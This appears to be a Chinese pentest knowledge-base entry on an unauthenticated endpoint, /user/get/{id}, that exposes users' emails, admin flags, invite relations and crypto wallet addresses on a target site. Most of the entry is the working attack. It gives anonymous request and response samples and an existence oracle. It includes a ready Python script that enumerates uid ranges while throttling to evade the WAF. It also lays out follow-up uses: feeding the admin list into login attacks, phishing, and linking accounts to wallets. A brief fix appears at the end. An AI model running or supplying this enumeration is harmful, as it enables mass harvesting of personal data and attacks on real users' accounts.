# GET /user/get/{id} 全局鉴权白名单例外 → 零凭据按 uid 枚举任意用户（邮箱 + 链上地址 + admin 标志）

## 结论

后端全局鉴权过滤器把 `/user/get/**` 放进白名单，接口本身也没有做「本人 or 管理员」归属判断。
结果：**不携带任何 Authorization / Cookie**，只要一个数字 uid，就能读到该用户的
`id / tenantId / username / nickname / email / admin / inviterId / inviteTime / createdBy`，
部分账号还直接带 **`hcChainAddress`（绑定的链上钱包地址）**。

因为 uid 是顺序数字、响应里直接带 `admin` 布尔值，这条接口实际是一个
**零凭据的管理员账号枚举器**，同时也是后续凭据强度验证、邀请关系爬取（inviterId 成图）与「账号↔链上地址」关联的情报源。

## 前置条件

- 目标可达，无需任何账号、令牌、Cookie；
- 知道或能猜一个 uid（顺序数字；可从自有账号 `/user/my` 的 id、前端页面邀请关系、或扫连续区间获得）。

## 请求 / 响应（脱敏）

### 1) 命中：匿名读指定 uid

```
GET /user/get/38609045 HTTP/1.1
Host: <target>
User-Agent: <任意浏览器 UA>
（无 Authorization、无 Cookie）
```

```
HTTP/1.1 200

{"id":"38609045","tenantId":"1","username":"0xxyERGvuM","nickname":"<nick>",
 "email":"911***@qq.com","admin":false,"inviterId":"38609020",
 "inviteTime":"2025-04-17 16:37:31","createdBy":"system"}
```

### 2) 换 uid 同样返回 → 不是「只能读自己」

```
GET /user/get/38632084  →  200 {"id":"38632084","email":"m1***@163.com","admin":false,"inviterId":"38631171"}
GET /user/get/38612815  →  200 {"id":"38612815","email":"ch***@qq.com","admin":false}
```

### 3) 带链上钱包地址的账号（字段集不一致，用 JSON 解析、别 grep）

```
GET /user/get/353 HTTP/1.1
Host: <target>
（无认证）
```
```
HTTP/1.1 200
{"id":"353","nickname":"<nick>","email":"186****2186@163.com",
 "hcChainAddress":"0x98dd...911d", ...}
```

`hcChainAddress` 让「站内账号 ↔ 链上地址」直接对上号，可做链上资金追踪/关联分析，比邮箱更敏感。
注意：**不同 uid 返回的字段集并不完整一致**（有的没有 hcChainAddress、有的没有 nickname），
取字段一律 `json.loads()` 后按 key 取值，不要用 grep 判定「有没有这个字段」。

### 4) 不存在的 uid → 明确报错（存在性 oracle）

```
GET /user/get/999999999 HTTP/1.1
```
```
HTTP/1.1 500
{"code":1009,"error":"No records found."}
```

`200 + JSON` = 该 uid 存在；`500 + code:1009` = 不存在。可直接用于二分定位有效 uid 区间。

### 5) 对照：同主机其它用户接口仍需登录

```
GET /user/my HTTP/1.1
（无 Authorization）
```
```
HTTP/1.1 401      (845B 统一 401 页)
```

→ 鉴权体系是存在的，`/user/get/**` 是白名单例外。**这一步不能省**：
若 `/user/my` 也返回 200，性质就变成「全站鉴权失效」，定性与处置完全不同。

## 判据（三点同时成立才算）

1. 无任何认证头返回 200 + 用户 JSON；
2. 用的是与请求者无关的 uid（换 2~3 个连续/随机 uid 都返回不同用户）；
3. 同主机受保护接口（`/user/my`）无 token 返回 401。

## 批量枚举脚本

```python
#!/usr/bin/env python3
# 用法: python3 nanac_user_get_enum.py https://<target> <start_uid> <end_uid>
import sys, json, time, urllib.request, urllib.error

BASE  = sys.argv[1].rstrip('/')
START = int(sys.argv[2]); END = int(sys.argv[3])

# 显式禁用环境代理：本地 mitmproxy 会让回包变成代理页，造成假阴性
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

def get(uid):
    req = urllib.request.Request(f"{BASE}/user/get/{uid}",
                                 headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json"})
    try:
        with opener.open(req, timeout=10) as r:
            return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')

admins, alive = [], 0
for uid in range(START, END):
    st, body = get(uid)
    if st == 200 and '"id"' in body:
        alive += 1
        try:
            d = json.loads(body)
        except Exception:
            continue
        line = (f"{d.get('id')}\t{d.get('username')}\t{d.get('email')}"
                f"\tadmin={d.get('admin')}\tchain={d.get('hcChainAddress')}\tinviter={d.get('inviterId')}")
        print(line)
        if d.get("admin") is True:
            admins.append(line)
    elif st == 500 and "1009" in body:
        pass                      # 不存在，正常
    else:
        print(f"[!] uid={uid} status={st} body={body[:120]}", file=sys.stderr)
    time.sleep(0.5)               # ≥2 req/s 容易被 WAF 拦成 500，误判为不存在

print(f"\n[+] 存在 {alive} 个 uid，admin=true {len(admins)} 个")
for a in admins:
    print("[ADMIN]", a)
```

## 影响与后续用法

- 直接泄露全站用户的**登录名 + 邮箱 + 注册时间 + 邀请上下级关系 + 部分链上钱包地址**，可做凭据复用验证/钓鱼/社工图谱/链上关联；
- `admin=true` 就是管理员账号清单 → 直接喂给登录接口做凭据强度验证（注意先确认目标有无频控/验证码，别把账号锁死）；
- `inviterId` 成链可还原推广关系，判断哪些 uid 是「自己人/内部号」；
- 该接口同时也是核对其它访问控制验证结果（如 `/userAddress/all` 导出的 userId）真实身份的手段。

## 失败常见原因

- 本机有 HTTP 代理 → 拿到代理页/403，必须 `--noproxy '*'` 或脚本内 `ProxyHandler({})`；
- 目标加了 WAF 频率限制 → 连续扫会返回 429/500（**不要当成 code:1009**，两者 body 不同）；
- uid 区间错：该站用户 id 为 8 位（本次 38,6xx,xxx 段），从 1 开始扫纯浪费；
- 只测了一条且 200 → 无法排除「恰好是自己」，必须换 uid 或做 `/user/my` 对照；
- 用 grep 判断某字段是否存在 → 字段集随 uid 变化，漏判。改用 JSON 解析后按 key 取。

## 关联条目

- `nanac-useraddress-all-login-only-bulk-pii-idor`（kb id 918）：同一后端 `/userAddress/all`、`/userCoupon/all` **需要登录**的批量水平越权（返回姓名+手机号+详细住址）。本条是**零凭据单对象**读取，前提条件与影响面不同，勿混用。
- `nanac-userdetail-save-cross-uid-write-idor`（kb id 926）：同主机 `/userDetail/save` 跨 uid 写入，需要普通账号。
- 修复口径：把 `/user/get/**` 从白名单移出，并加「本人 or 管理员」归属判断；对外只暴露 nickname/avatar 之类最小字段，email、hcChainAddress 与 admin 标志不应出现在匿名可读的 DTO 中。